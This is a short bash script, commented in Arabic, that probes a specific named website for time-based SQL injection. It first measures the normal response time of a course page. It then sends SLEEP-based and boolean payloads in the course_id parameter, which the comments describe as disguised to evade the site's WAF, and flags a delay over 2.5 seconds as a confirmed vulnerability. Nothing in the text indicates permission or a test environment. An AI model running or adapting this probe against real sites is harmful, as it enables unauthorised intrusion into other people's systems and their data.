#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

echo "=== 1. قياس الوقت الطبيعي للصفحة ==="
START=$(date +%s%N)
curl -s -o /dev/null -A "$UA" "$SITE/view_course.php?course_id=28"
END=$(date +%s%N)
NORMAL_TIME=$(( (END - START) / 1000000 ))
echo "الوقت الطبيعي: $NORMAL_TIME ملي ثانية"

echo -e "\n=== 2. اختبار Time-Based SQLi (ما نتأثر بحجب الـ WAF) ==="
# بايلودات متخفية لتجاوز الـ WAF
PAYLOADS=(
  "28 AND SLEEP(3)"
  "28%20AND%20SLEEP(3)"
  "28' AND SLEEP(3) --"
  "28 AND (SELECT 1 FROM (SELECT SLEEP(3))a)"
  "28 AND 1=1"
  "28 AND 1=2"
)

for payload in "${PAYLOADS[@]}"; do
    echo "--- جاري قياس البايلود: $payload ---"
    START=$(date +%s%N)
    curl -s -o /dev/null -A "$UA" "$SITE/view_course.php?course_id=$payload"
    END=$(date +%s%N)
    TIME=$(( (END - START) / 1000000 ))
    echo "الوقت: $TIME ملي ثانية"
    
    # إذا الوقت تجاوز 2.5 ثانية، يعني الثغرة موجودة
    if [ "$TIME" -gt 2500 ]; then
        echo "[!!!] ثغرة Time-Based SQLi مؤكدة!"
        echo "الوقت تأخر إلى: $TIME ملي ثانية"
        break
    fi
done
